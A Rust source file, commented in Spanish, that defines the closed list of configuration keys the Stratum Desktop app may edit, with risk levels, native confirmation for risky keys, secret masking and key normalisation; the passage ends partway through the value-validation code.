//! Ajustes editables de Desktop: el `.stratumrc.json` **global**, con la
//! misma validación que `stratum config`.
//!
//! ```text
//! webview ── desktop_settings_set(clave, valor) ──► commands.rs
//!                                                     │ clasifica la clave (lista cerrada, aquí)
//!                                                     │ nivel B: ventana nativa (settings_gate.rs)
//!                                                     ▼
//!                       `stratum config set --global --json --stdin <clave>`  (settings_cli.rs)
//! ```
//!
//! Reglas que no se rompen (`docs/STRATUM_CLIENT_ARCHITECTURE.md` §8):
//!
//!  - **Lo escribe la CLI instalada**, que valida con su Zod y escribe de forma
//!    atómica: Desktop no duplica el esquema ni toca el JSON. Por el protocolo
//!    no pasa nada de esto (el daemon no expone la configuración).
//!  - **El nivel lo decide este fichero**, sobre la clave normalizada. El
//!    webview nunca lo dice. Solo se escribe lo que está en [`SPECS`] (lista
//!    cerrada): lo desconocido y lo que ejecuta código o abre acceso es nivel C
//!    y no se edita desde aquí.
//!      - **A**: preferencias inocuas, directo.
//!      - **B**: cambian la superficie de riesgo; solo tras confirmar en la
//!        ventana nativa y comprobando que el valor no cambió mientras tanto.
//!        Aquí están todas las listas y mapas (`settings_lists.rs`), que se
//!        cambian de elemento en elemento.
//!  - **El webview no recibe secretos**: llegan como máscara (`set`, y el nombre
//!    de la variable si es `${VAR}`). La clave nueva no vuelve, ni va a la
//!    ventana de confirmación, ni a un log, ni a la línea de comandos (va por la
//!    entrada estándar).
//!  - Falla cerrado: una CLI que no existe, es vieja o contesta algo que no se
//!    entiende deja el editor en solo lectura; un fichero de un Stratum más
//!    nuevo, también.

use crate::settings_lists::{self as lists, CollectionView, Shape};
use dot_link::state::{CommandError, CommandErrorKind};
use serde::Serialize;
use serde_json::{json, Map, Value};
use std::collections::BTreeMap;
use std::path::Path;

// ---------------------------------------------------------------------------
// La CLI y la confirmación, como interfaces (para probar sin procesos ni ventanas)
// ---------------------------------------------------------------------------

/// Lo que devuelve la CLI cuando termina bien.
#[derive(Debug, Clone)]
pub struct CliOutput {
    pub stdout: String,
}

/// Por qué la CLI no dio una respuesta.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CliError {
    /// No hay `stratum` que ejecutar.
    NotFound,
    /// No terminó a tiempo (no se sabe si llegó a escribir).
    Timeout,
    /// Terminó con error: nada se escribió.
    Failed { stderr: String },
    /// No se pudo ni lanzar o hablarle.
    Io(String),
}

/// Ejecuta `stratum <args>` con `stdin` opcional. Los argumentos son siempre
/// palabras fijas o una clave ya normalizada; lo que escribe la persona va por
/// `stdin`.
pub trait CliRunner {
    fn run(&self, args: &[&str], stdin: Option<&str>) -> Result<CliOutput, CliError>;
}

/// Lo que enseña la ventana de confirmación. Sin el valor nuevo de un secreto.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ConfirmRequest {
    pub label: String,
    pub key: String,
    pub old: Option<String>,
    pub new: Option<String>,
    pub note: Option<String>,
}

/// Quien pide a la persona que confirme en una superficie que el webview no
/// controla. `Ok` solo si confirmó.
pub trait Confirmer {
    fn confirm(&self, request: &ConfirmRequest) -> Result<(), CommandError>;
}

// ---------------------------------------------------------------------------
// Errores
// ---------------------------------------------------------------------------

fn error(kind: CommandErrorKind, message: impl Into<String>) -> CommandError {
    CommandError::new(kind, message)
}

fn invalid(message: impl Into<String>) -> CommandError {
    error(CommandErrorKind::Invalid, message)
}

fn rejected(message: impl Into<String>) -> CommandError {
    error(CommandErrorKind::Rejected, message)
}

pub fn not_confirmed(reason: &str, message: &str) -> CommandError {
    CommandError {
        kind: CommandErrorKind::NotConfirmed,
        code: None,
        reason: Some(reason.into()),
        message: message.into(),
    }
}

fn clip(text: &str, max: usize) -> String {
    let mut out: String = text.chars().take(max).collect();
    if text.chars().count() > max {
        out.push('…');
    }
    out
}

/// Quita de un mensaje de la CLI cualquier trozo de lo que se estaba escribiendo.
fn scrub(message: &str, secrets: &[&str]) -> String {
    let mut out = message.trim().to_string();
    for secret in secrets.iter().filter(|s| !s.is_empty()) {
        // También como saldría dentro de un JSON.
        let quoted = json!(secret).to_string();
        out = out.replace(&quoted[1..quoted.len() - 1], "••••");
        out = out.replace(secret, "••••");
    }
    clip(&out, 600)
}

// ---------------------------------------------------------------------------
// La lista cerrada: qué se puede editar y con qué nivel
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
pub enum Level {
    /// Libre.
    A,
    /// Pide confirmación nativa.
    B,
}

/// Qué hay que reiniciar para que el cambio surta efecto.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Restart {
    /// Una sesión nueva.
    Session,
    /// Reiniciar el daemon (`stratum daemon stop` y volver a abrir Desktop).
    Daemon,
    /// Volver a abrir Desktop (lee `desktop.*` al arrancar).
    App,
}

#[derive(Debug, Clone, Copy)]
pub enum Kind {
    Bool,
    Enum(&'static [&'static str]),
    Int(i64, i64),
    Num(f64, f64),
    Text(usize),
    Url,
    Secret,
    /// `"auto"` o un entero positivo.
    AutoOrInt,
    /// Alias de un provider ya configurado.
    Alias,
    /// `"terminal"` o `#RRGGBB`.
    Color,
    /// Ruta absoluta, `~/…` o vacía.
    Folder,
    /// Sí, no, o sin definir (lo decide Stratum): se enseña distinto de «no».
    OptBool,
    /// Una lista o un mapa: el valor que se pide es una operación.
    Collection(Shape),
}

impl Kind {
    fn name(self) -> &'static str {
        match self {
            Kind::Bool => "bool",
            Kind::Enum(_) => "enum",
            Kind::Int(..) => "int",
            Kind::Num(..) => "number",
            Kind::Text(_) => "text",
            Kind::Url => "url",
            Kind::Secret => "secret",
            Kind::AutoOrInt => "autoInt",
            Kind::Alias => "alias",
            Kind::Color => "color",
            Kind::Folder => "path",
            Kind::OptBool => "optBool",
            Kind::Collection(shape) => shape.name(),
        }
    }
}

pub struct Spec {
    /// Ruta con puntos; `*` es un nombre elegido por la persona (alias, entorno).
    pub path: &'static str,
    pub section: &'static str,
    pub label: &'static str,
    pub hint: &'static str,
    pub kind: Kind,
    pub level: Level,
}

const fn spec(
    path: &'static str,
    section: &'static str,
    label: &'static str,
    hint: &'static str,
    kind: Kind,
    level: Level,
) -> Spec {
    Spec {
        path,
        section,
        label,
        hint,
        kind,
        level,
    }
}

use Kind::*;
use Level::{A, B};

const LOG_LEVELS: &[&str] = &["trace", "debug", "info", "warn", "error", "silent"];
const BACKENDS: &[&str] = &["meta", "duckduckgo", "tavily", "brave", "serpapi"];
const TIERS: &[&str] = &["production", "staging", "development"];
const POLICIES: &[&str] = &["allow", "ask", "confirm-always"];
const CONFIRMATIONS: &[&str] = &["typed", "simple"];
const JOB_ACCESS: &[&str] = &["own", "read", "manage"];
const ERROR_FORMATS: &[&str] = &["xml", "json"];
const VERBOSITY: &[&str] = &["compact", "standard", "verbose"];
const GUIDES: &[&str] = &["inline", "pointers"];

/// Secciones del formulario, en orden. `providers` y `entornos` se pintan aparte.
pub const SECTIONS: &[(&str, &str, &str)] = &[
    (
        "model",
        "Modelo por defecto",
        "Qué provider usa Stratum cuando no le dices otro.",
    ),
    (
        "memory",
        "Memoria",
        "Lo que recuerda Stratum entre sesiones.",
    ),
    (
        "context",
        "Contexto",
        "Cuánto cabe en la ventana del modelo y cómo se reparte.",
    ),
    (
        "tools",
        "Herramientas",
        "Límites y permisos de las herramientas del agente.",
    ),
    ("agent", "Agente", "El bucle del agente y sus subagentes."),
    (
        "logging",
        "Registro y trazas",
        "Qué se apunta de cada sesión.",
    ),
    (
        "environments",
        "Entornos",
        "Cómo trata Stratum los destinos que marques (producción, pruebas…).",
    ),
    ("session", "Sesión", "Perfil de herramientas y planes."),
    (
        "daemon",
        "Daemon",
        "El proceso local que aloja las sesiones.",
    ),
    ("desktop", "Desktop", "Esta aplicación."),
    (
        "cli",
        "Interfaz de la CLI",
        "Aspecto de la terminal y ayudas de la CLI.",
    ),
];

/// La lista cerrada de claves editables. Todo lo demás es nivel C.
pub const SPECS: &[Spec] = &[
    // Provider y modelo por defecto. El resto del provider lo edita su formulario.
    spec(
        "provider.default",
        "model",
        "Provider por defecto",
        "Uno de los providers configurados.",
        Alias,
        A,
    ),
    spec(
        "provider.providers.*.model",
        "providers",
        "Modelo por defecto",
        "",
        Text(128),
        A,
    ),
    spec(
        "provider.providers.*.contextWindow",
        "providers",
        "Ventana de contexto",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    spec(
        "provider.providers.*.baseUrl",
        "providers",
        "Dirección (baseUrl)",
        "",
        Url,
        B,
    ),
    spec(
        "provider.providers.*.apiKey",
        "providers",
        "Clave de API",
        "",
        Secret,
        B,
    ),
    spec(
        "provider.providers.*.timeouts.headersMs",
        "providers",
        "Plazo hasta la primera respuesta (ms)",
        "0 lo desactiva. Sin definir: 120 000.",
        Int(0, 86_400_000),
        B,
    ),
    spec(
        "provider.providers.*.timeouts.idleMs",
        "providers",
        "Plazo sin recibir nada (ms)",
        "0 lo desactiva. Sin definir: 300 000.",
        Int(0, 86_400_000),
        B,
    ),
    spec(
        "provider.providers.*.cache.usage",
        "providers",
        "Caché: el servidor dice cuánto reutiliza",
        "",
        OptBool,
        B,
    ),
    spec(
        "provider.providers.*.cache.automaticPrefix",
        "providers",
        "Caché: reutiliza solo el principio del prompt",
        "",
        OptBool,
        B,
    ),
    spec(
        "provider.providers.*.cache.explicitBreakpoints",
        "providers",
        "Caché: marcar los tramos (cache_control)",
        "Cambia la petición: actívalo solo si el servidor lo admite.",
        OptBool,
        B,
    ),
    spec(
        "provider.providers.*.cache.cacheKey",
        "providers",
        "Caché: enviar prompt_cache_key",
        "Cambia la petición: actívalo solo si el servidor lo admite.",
        OptBool,
        B,
    ),
    spec(
        "provider.providers.*.cache.sessionAffinity",
        "providers",
        "Caché: enviar session_id",
        "Cambia la petición: actívalo solo si el servidor lo admite.",
        OptBool,
        B,
    ),
    spec(
        "provider.providers.*.models",
        "providers",
        "Ajustes por modelo",
        "Ventana y visión de un modelo concreto. Ganan a los del provider.",
        Collection(Shape::Models),
        B,
    ),
    // Memoria.
    spec(
        "memory.retrievalTopK",
        "memory",
        "Recuerdos que se recuperan",
        "Cuántas decisiones entran en el contexto.",
        Int(1, 100),
        A,
    ),
    spec(
        "memory.similarityThreshold",
        "memory",
        "Umbral de parecido",
        "De 0 a 1: a partir de qué parecido dos recuerdos se funden.",
        Num(0.0, 1.0),
        A,
    ),
    spec(
        "memory.autoExtract",
        "memory",
        "Extraer recuerdos solo",
        "El agente apunta decisiones al terminar.",
        Bool,
        A,
    ),
    spec(
        "memory.embeddingWarmup",
        "memory",
        "Calentar el modelo de embeddings",
        "",
        Bool,
        A,
    ),
    spec(
        "memory.embeddingModel",
        "memory",
        "Modelo de embeddings",
        "Se descarga la primera vez que se usa.",
        Text(200),
        B,
    ),
    spec(
        "memory.embeddingDimension",
        "memory",
        "Dimensión de los embeddings",
        "Tiene que coincidir con el modelo.",
        Int(1, 65_536),
        B,
    ),
    spec(
        "memory.extractionModel",
        "memory",
        "Modelo que extrae recuerdos",
        "",
        Text(128),
        B,
    ),
    spec(
        "memory.embeddingEndpoint.url",
        "memory",
        "Servidor de embeddings (dirección)",
        "Los textos de la memoria salen hacia ese servidor.",
        Url,
        B,
    ),
    spec(
        "memory.embeddingEndpoint.model",
        "memory",
        "Servidor de embeddings (modelo)",
        "",
        Text(128),
        B,
    ),
    spec(
        "memory.embeddingEndpoint.apiKey",
        "memory",
        "Servidor de embeddings (clave)",
        "",
        Secret,
        B,
    ),
    spec(
        "memory.session.enabled",
        "memory",
        "Memoria de sesión",
        "Resume lo antiguo de una conversación larga.",
        Bool,
        A,
    ),
    spec(
        "memory.session.compactAt",
        "memory",
        "Compactar al llegar a",
        "Fracción del presupuesto de entrada (0,2 a 0,95).",
        Num(0.2, 0.95),
        A,
    ),
    spec(
        "memory.session.targetContext",
        "memory",
        "Dejar el contexto en",
        "Fracción tras compactar (0,1 a 0,9).",
        Num(0.1, 0.9),
        A,
    ),
    spec(
        "memory.session.timeoutMs",
        "memory",
        "Plazo de la compactación (ms)",
        "",
        Int(1, 3_600_000),
        A,
    ),
    spec(
        "memory.session.allowRemote",
        "memory",
        "Permitir un modelo remoto para la memoria de sesión",
        "El contenido de la conversación sale hacia otro provider.",
        Bool,
        B,
    ),
    spec(
        "memory.session.extractor.provider",
        "memory",
        "Memoria de sesión: provider que extrae",
        "",
        Text(64),
        B,
    ),
    spec(
        "memory.session.extractor.model",
        "memory",
        "Memoria de sesión: modelo que extrae",
        "",
        Text(128),
        B,
    ),
    spec(
        "memory.session.summarizer.provider",
        "memory",
        "Memoria de sesión: provider que resume",
        "",
        Text(64),
        B,
    ),
    spec(
        "memory.session.summarizer.model",
        "memory",
        "Memoria de sesión: modelo que resume",
        "",
        Text(128),
        B,
    ),
    // Contexto.
    spec(
        "context.maxTokens",
        "context",
        "Ventana máxima",
        "«auto» o un número de tokens.",
        AutoOrInt,
        A,
    ),
    spec(
        "context.reserveOutput",
        "context",
        "Reserva para la respuesta",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    spec(
        "context.recent.maxTokens",
        "context",
        "Tope de la conversación reciente",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    spec(
        "context.sessionMemory.maxTokens",
        "context",
        "Tope de la memoria de sesión",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    spec(
        "context.projectMemory.maxTokens",
        "context",
        "Tope de la memoria del proyecto",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    spec(
        "context.globalMemory.maxTokens",
        "context",
        "Tope de la memoria global",
        "Tokens.",
        Int(1, 100_000_000),
        A,
    ),
    // Herramientas.
    spec(
        "tools.confirmDestructive",
        "tools",
        "Confirmar lo destructivo",
        "Pedir confirmación antes de borrar, formatear…",
        Bool,
        B,
    ),
    spec(
        "tools.auditLog",
        "tools",
        "Auditar los comandos",
        "Apunta cada comando que ejecuta el agente.",
        Bool,
        B,
    ),
    spec(
        "tools.bashTimeout",
        "tools",
        "Plazo de un comando (ms)",
        "",
        Int(1, 86_400_000),
        A,
    ),
    spec(
        "tools.execMaxBytes",
        "tools",
        "Salida máxima de un comando (bytes)",
        "",
        Int(1, 1_073_741_824),
        A,
    ),
    spec(
        "tools.webSearch.backend",
        "tools",
        "Buscador web",
        "A quién se envían las búsquedas.",
        Enum(BACKENDS),
        B,
    ),
    spec(
        "tools.webSearch.apiKey",
        "tools",
        "Buscador web: clave",
        "",
        Secret,
        B,
    ),
    spec(
        "tools.webSearch.tavilyApiKey",
        "tools",
        "Tavily: clave",
        "",
        Secret,
        B,
    ),
    spec(
        "tools.webSearch.maxResults",
        "tools",
        "Resultados por búsqueda",
        "",
        Int(1, 20),
        A,
    ),
    // Navegador del agente. El ejecutable y los hosts que cuentan como locales
    // (`tools.browser.executable|allowHosts`) no están aquí: son C (solo CLI).
    spec(
        "tools.browser.enabled",
        "tools",
        "Navegador del agente",
        "Deja al agente abrir y probar la app en un Edge o Chrome instalado (headless).",
        Bool,
        A,
    ),
    spec(
        "tools.browser.idleMinutes",
        "tools",
        "Minutos sin uso antes de cerrar el navegador",
        "",
        Int(1, 1440),
        A,
    ),
    spec(
        "tools.jobs.enabled",
        "tools",
        "Procesos en segundo plano",
        "Deja al agente lanzar procesos que siguen vivos.",
        Bool,
        B,
    ),
    spec(
        "tools.jobs.subagentAccess",
        "tools",
        "Qué ve un subagente de los procesos",
        "",
        Enum(JOB_ACCESS),
        B,
    ),
    spec(
        "tools.jobs.maxRunning",
        "tools",
        "Procesos a la vez",
        "",
        Int(1, 1_000),
        A,
    ),
    spec(
        "tools.jobs.maxRetained",
        "tools",
        "Procesos que se conservan",
        "",
        Int(1, 100_000),
        A,
    ),
    spec(
        "tools.jobs.maxOutputChars",
        "tools",
        "Salida máxima de un proceso (caracteres)",
        "",
        Int(1, 1_000_000_000),
        A,
    ),
    spec(
        "tools.jobs.maxTotalOutputChars",
        "tools",
        "Salida máxima de todos los procesos (caracteres)",
        "",
        Int(1, 2_000_000_000),
        A,
    ),
    spec(
        "tools.jobs.readChars",
        "tools",
        "Lectura por defecto (caracteres)",
        "",
        Int(1, 10_000_000),
        A,
    ),
    spec(
        "tools.jobs.maxReadChars",
        "tools",
        "Lectura máxima (caracteres)",
        "",
        Int(1, 10_000_000),
        A,
    ),
    spec(
        "tools.jobs.maxRuntimeMs",
        "tools",
        "Duración máxima de un proceso (ms)",
        "",
        Int(1, 604_800_000),
        A,
    ),
    spec(
        "tools.jobs.maxWaitMs",
        "tools",
        "Espera máxima (ms)",
        "",
        Int(1, 3_600_000),
        A,
    ),
    spec(
        "tools.webFetch.allowHosts",
        "tools",
        "Hosts privados que puede leer web_fetch",
        "Lo público no hace falta añadirlo. host o host:puerto; *. vale por cualquier subdominio.",
        Collection(Shape::Hosts),
        B,
    ),
    spec(
        "tools.guardedCommands",
        "tools",
        "Comandos vigilados",
        "Desde aquí solo se endurecen.",
        Collection(Shape::Guards),
        B,
    ),
    spec(
        "tools.destructivePatterns",
        "tools",
        "Palabras que cuentan como destructivas",
        "Piden confirmar el comando que las lleve. Desde aquí solo se añaden.",
        Collection(Shape::Patterns),
        B,
    ),
    spec(
        "tools.redaction.extraPatterns",
        "tools",
        "Textos que se ocultan en las salidas",
        "Además de las claves que Stratum ya reconoce. Desde aquí solo se añaden.",
        Collection(Shape::Redaction),
        B,
    ),
    // Agente.
    spec(
        "agent.maxIterations",
        "agent",
        "Vueltas máximas por turno",
        "",
        Int(1, 10_000),
        A,
    ),
    spec(
        "agent.maxToolRetries",
        "agent",
        "Reintentos de una herramienta",
        "",
        Int(1, 100),
        A,
    ),
    spec(
        "agent.toolErrorFormat",
        "agent",
        "Formato de los errores de herramienta",
        "",
        Enum(ERROR_FORMATS),
        A,
    ),
    spec(
        "agent.compressionKeepRounds",
        "agent",
        "Rondas que se conservan al comprimir",
        "",
        Int(1, 1_000),
        A,
    ),
    spec(
        "agent.compressionThreshold",
        "agent",
        "Comprimir al llegar a",
        "Fracción de la ventana (0,1 a 1).",
        Num(0.1, 1.0),
        A,
    ),
    spec(
        "agent.compressorModel",
        "agent",
        "Modelo que comprime",
        "",
        Text(128),
        A,
    ),
    spec(
        "agent.compressionTimeoutMs",
        "agent",
        "Plazo de la compresión (ms)",
        "",
        Int(1, 3_600_000),
        A,
    ),
    spec(
        "agent.compressionReusePrefix",
        "agent",
        "Reusar el prefijo al comprimir",
        "",
        Bool,
        A,
    ),
    spec(
        "agents.defaultProfile",
        "agent",
        "Perfil por defecto",
        "",
        Text(64),
        A,
    ),
    spec(
        "agents.maxConcurrency",
        "agent",
        "Subagentes a la vez",
        "",
        Int(1, 64),
        A,
    ),
    spec(
        "agents.subagentRetentionDays",
        "agent",
        "Días que se conservan los subagentes",
        "0 = no purgar.",
        Int(0, 3_650),
        A,
    ),
    spec(
        "agents.subagentTimeoutMs",
        "agent",
        "Plazo de un subagente (ms)",
        "0 = sin plazo.",
        Int(0, 604_800_000),
        A,
    ),
    spec(
        "agents.subagentMaxIterations",
        "agent",
        "Vueltas máximas de un subagente",
        "",
        Int(1, 10_000),
        A,
    ),
    // Registro y trazas.
    spec(
        "logging.level",
        "logging",
        "Nivel del log",
        "",
        Enum(LOG_LEVELS),
        A,
    ),
    spec(
        "logging.stderr",
        "logging",
        "Log por la salida de errores",
        "",
        Bool,
        A,
    ),
    spec(
        "logging.redact",
        "logging",
        "Ocultar secretos en el log",
        "Apagarlo puede dejar claves en los ficheros de log.",
        Bool,
        B,
    ),
    spec(
        "logging.file.enabled",
        "logging",
        "Log en fichero",
        "",
        Bool,
        A,
    ),
    spec(
        "logging.file.maxBytes",
        "logging",
        "Tamaño máximo de un fichero de log (bytes)",
        "",
        Int(1, 1_073_741_824),
        A,
    ),
    spec(
        "logging.file.maxFiles",
        "logging",
        "Ficheros de log que se conservan",
        "",
        Int(1, 1_000),
        A,
    ),
    spec(
        "trace.enabled",
        "logging",
        "Guardar la traza de cada sesión",
        "",
        Bool,
        A,
    ),
    spec(
        "trace.retentionDays",
        "logging",
        "Días que se conserva la traza",
        "0 = no purgar.",
        Int(0, 3_650),
        A,
    ),
    spec(
        "trace.maxFieldChars",
        "logging",
        "Tamaño máximo de un campo de la traza",
        "",
        Int(1_000, 100_000_000),
        A,
    ),
    spec(
        "trace.screenshots",
        "logging",
        "Guardar las capturas de pantalla en la traza",
        "Se guardan en disco sin ocultar nada.",
        Bool,
        B,
    ),
    // Entornos.
    spec(
        "environments.*.match",
        "environments",
        "Destinos",
        "local, ssh:<alias>, container:<nombre>, o un patrón con * y ?.",
        Collection(Shape::Targets),
        B,
    ),
    spec(
        "environments.*.tier",
        "environments",
        "Nivel",
        "",
        Enum(TIERS),
        B,
    ),
    spec(
        "environments.*.policy",
        "environments",
        "Política",
        "",
        Enum(POLICIES),
        B,
    ),
    spec(
        "environments.*.requirePlan",
        "environments",
        "Exigir un plan",
        "",
        Bool,
        B,
    ),
    spec(
        "environments.*.readOnly",
        "environments",
        "Solo lectura",
        "",
        Bool,
        B,
    ),
    spec(
        "environments.*.confirmation",
        "environments",
        "Confirmación",
        "",
        Enum(CONFIRMATIONS),
        B,
    ),
    // Sesión.
    spec(
        "session.profile",
        "session",
        "Perfil de herramientas",
        "«auto» elige según la infraestructura a la vista.",
        Text(64),
        B,
    ),
    spec(
        "session.planRetentionDays",
        "session",
        "Días que se conservan los planes",
        "0 = no purgar.",
        Int(0, 3_650),
        A,
    ),
    // Daemon.
    spec(
        "daemon.idleExitMinutes",
        "daemon",
        "Apagarse tras (minutos sin actividad)",
        "0 = nunca.",
        Num(0.0, 100_000.0),
        A,
    ),
    spec(
        "daemon.eventBuffer",
        "daemon",
        "Eventos que guarda por sesión",
        "",
        Int(16, 100_000),
        A,
    ),
    spec(
        "daemon.maxSessions",
        "daemon",
        "Sesiones vivas a la vez",
        "",
        Int(1, 256),
        A,
    ),
    spec(
        "daemon.autoStart",
        "daemon",
        "La CLI arranca el daemon sola",
        "",
        Bool,
        B,
    ),
    spec(
        "daemon.detachedTtlMinutes",
        "daemon",
        "Minutos que espera a una sesión desconectada",
        "0 = sin plazo.",
        Num(0.0, 100_000.0),
        A,
    ),
    spec(
        "daemon.approvalTimeoutMinutes",
        "daemon",
        "Minutos que espera una aprobación sin nadie delante",
        "Pasado el plazo se deniega. 0 = sin plazo.",
        Num(0.0, 100_000.0),
        B,
    ),
    spec(
        "daemon.persistSessions",
        "daemon",
        "Guardar las sesiones del daemon en disco",
        "",
        Bool,
        B,
    ),
    // Desktop.
    spec(
        "desktop.notifications.enabled",
        "desktop",
        "Notificaciones del sistema",
        "",
        Bool,
        A,
    ),
    spec(
        "desktop.notifications.minSeconds",
        "desktop",
        "Avisar si la respuesta tarda más de (s)",
        "",
        Num(0.0, 3600.0),
        A,
    ),
    spec(
        "desktop.globalHotkey",
        "desktop",
        "Atajo global",
        "Trae la ventana al frente. Vacío = ninguno.",
        Text(64),
        A,
    ),
    spec(
        "desktop.updates.autoCheck",
        "desktop",
        "Buscar actualizaciones al abrir",
        "",
        Bool,
        A,
    ),
    spec(
        "desktop.workspaces.root",
        "desktop",
        "Carpeta de las conversaciones",
        "Dónde guarda Desktop los ficheros de cada conversación.",
        Folder,
        B,
    ),
    spec(
        "desktop.workspaces.maxFileMB",
        "desktop",
        "Tope por fichero (MB)",
        "",
        Num(0.001, 4096.0),
        A,
    ),
    spec(
        "desktop.workspaces.maxWorkspaceMB",
        "desktop",
        "Tope por conversación (MB)",
        "",
        Num(0.001, 65_536.0),
        A,
    ),
    spec(
        "desktop.workspaces.compressAfterDays",
        "desktop",
        "Días hasta comprimir una conversación",
        "0 = nunca. Sin efecto desde M12.",
        Num(0.0, 3650.0),
        A,
    ),
    spec(
        "desktop.workspaces.deleteAfterDays",
        "desktop",
        "Días hasta borrar una conversación",
        "0 = nunca. Sin efecto desde M12.",
        Num(0.0, 3650.0),
        A,
    ),
    // Interfaz de la CLI.
    spec(
        "tui.background",
        "cli",
        "Fondo de la terminal",
        "«terminal» o un color #RRGGBB.",
        Color,
        A,
    ),
    spec(
        "tui.verbosity",
        "cli",
        "Detalle al cerrar un turno",
        "",
        Enum(VERBOSITY),
        A,
    ),
    spec(
        "prompt.guides",
        "cli",
        "Guías del prompt",
        "",
        Enum(GUIDES),
        A,
    ),
    spec("skills.enabled", "cli", "Skills", "", Bool, A),
    spec(
        "snapshots.enabled",
        "cli",
        "Deshacer por turno",
        "",
        Bool,
        A,
    ),
    spec(
        "snapshots.maxFileBytes",
        "cli",
        "Tamaño máximo de un fichero en una instantánea (bytes)",
        "",
        Int(1, 1_073_741_824),
        A,
    ),
    spec(
        "snapshots.retentionDays",
        "cli",
        "Días que se conservan las instantáneas",
        "0 = no purgar.",
        Int(0, 3_650),
        A,
    ),
    spec(
        "snapshots.timeoutMs",
        "cli",
        "Plazo de una instantánea (ms)",
        "",
        Int(1, 3_600_000),
        A,
    ),
    spec(
        "snapshots.maxFiles",
        "cli",
        "Ficheros máximos por instantánea",
        "",
        Int(1, 10_000_000),
        A,
    ),
];

/// Lo que se enseña como «solo CLI» aunque no se pueda editar: nombre y las
/// claves que abarca. Solo se dice si hay algo definido, nunca su valor.
pub const CLI_ONLY: &[(&str, &[&str])] = &[
    ("Plugins (ejecutan código)", &["plugins"]),
    ("Servidores MCP (lanzan procesos)", &["mcp"]),
    ("Conectores del asistente de Dot", &["companion"]),
    ("Hosts SSH", &["ssh"]),
    ("La caja (contenedor)", &["box"]),
    ("Canales externos (Telegram)", &["channels"]),
    ("Generación de imágenes", &["imageGeneration"]),
    ("Language servers (LSP)", &["lsp"]),
    ("Comando de pruebas", &["tools.testCommand"]),
    (
        "Rutas sensibles que no piden confirmar",
        &["tools.sensitivePathAllowlist"],
    ),
    (
        "Navegador del agente: binario y hosts",
        &["tools.browser.executable", "tools.browser.allowHosts"],
    ),
    ("Perfiles de sesión propios", &["session.profiles"]),
    (
        "Rutas de la memoria",
        &[
            "memory.projectFile",
            "memory.globalFile",
            "memory.decisionsFile",
            "memory.vectorDb",
        ],
    ),
    (
        "Otras rutas y listas",
        &[
            "logging.file.dir",
            "trace.dir",
            "prompt.guidesDir",
            "skills.registryFile",
            "skills.builtin",
        ],
    ),
    ("Precio de cada provider", &["provider.providers.*.pricing"]),
];

/// Secciones de primer nivel que nunca se editan desde aquí, pase lo que pase
/// con la lista de arriba (defensa en profundidad).
const NEVER_EDITABLE: &[&str] = &[
    "plugins",
    "mcp",
    "ssh",
    "box",
    "companion",
    "channels",
    "imageGeneration",
    "lsp",
    "schemaVersion",
];

// ---------------------------------------------------------------------------
// Normalizar y clasificar la clave
// ---------------------------------------------------------------------------

const MAX_KEY_CHARS: usize = 160;
const MAX_SEGMENTS: usize = 8;

/// Un nombre elegido por la persona (alias de provider, nombre de entorno): el
/// mismo patrón que el esquema de entornos.
pub fn is_name(text: &str) -> bool {
    let mut chars = text.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    text.len() <= 32
        && first.is_ascii_alphanumeric()
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

/// Parte una clave con puntos en tramos, rechazando todo lo que no sea una
/// clave de configuración llana: vacíos, `..`, corchetes, barras, espacios,
/// control, prototipos, demasiado larga o profunda.
pub fn normalize_key(raw: &str) -> Result<Vec<String>, CommandError> {
    let bad = || invalid("Esa clave de configuración no es válida.");
    if raw.is_empty() || raw.chars().count() > MAX_KEY_CHARS {
        return Err(bad());
    }
    let segments: Vec<&str> = raw.split('.').collect();
    if segments.len() > MAX_SEGMENTS {
        return Err(bad());
    }
    for segment in &segments {
        let plain = !segment.is_empty()
            && segment
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
        let proto = matches!(*segment, "__proto__" | "constructor" | "prototype");
        if !plain || proto {
            return Err(bad());
        }
    }
    Ok(segments.into_iter().map(str::to_string).collect())
}

fn matches_spec(spec: &Spec, segments: &[String]) -> bool {
    let pattern: Vec<&str> = spec.path.split('.').collect();
    pattern.len() == segments.len()
        && pattern
            .iter()
            .zip(segments)
            .all(|(p, s)| if *p == "*" { is_name(s) } else { p == s })
}

pub enum Class {
    /// Se puede editar, con este nivel.
    Editable(&'static Spec),
    /// Nivel C: solo lectura, «edítalo con `stratum config`».
    CliOnly,
}

/// El nivel de una clave. Lista cerrada: lo que no está en [`SPECS`] es C.
pub fn classify(segments: &[String]) -> Class {
    if segments
        .first()
        .is_some_and(|first| NEVER_EDITABLE.contains(&first.as_str()))
    {
        return Class::CliOnly;
    }
    SPECS
        .iter()
        .find(|s| matches_spec(s, segments))
        .map_or(Class::CliOnly, Class::Editable)
}

/// La entrada de [`SPECS`] con esa ruta exacta (con su `*`).
fn spec_for(path: &str) -> &'static Spec {
    SPECS
        .iter()
        .find(|s| s.path == path)
        .expect("la ruta está en SPECS")
}

pub fn restart_of(segments: &[String]) -> Restart {
    match segments.first().map(String::as_str) {
        Some("desktop") => Restart::App,
        Some("daemon" | "logging" | "trace") => Restart::Daemon,
        _ => Restart::Session,
    }
}

// ---------------------------------------------------------------------------
// Valores
// ---------------------------------------------------------------------------

/// `${NOMBRE}` entero: una referencia a una variable de entorno (no es secreto).
pub fn pure_env_ref(text: &str) -> Option<&str> {
    let name = text.strip_prefix("${")?.strip_suffix('}')?;
    let mut chars = name.chars();
    let first = chars.next()?;
    (name.len() <= 128
        && (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_'))
    .then_some(name)
}

fn clean_text(text: &str, max: usize) -> bool {
    text.chars().count() <= max && !text.chars().any(char::is_control)
}

/// Comprueba el valor contra el tipo de la clave y devuelve el que se escribirá.
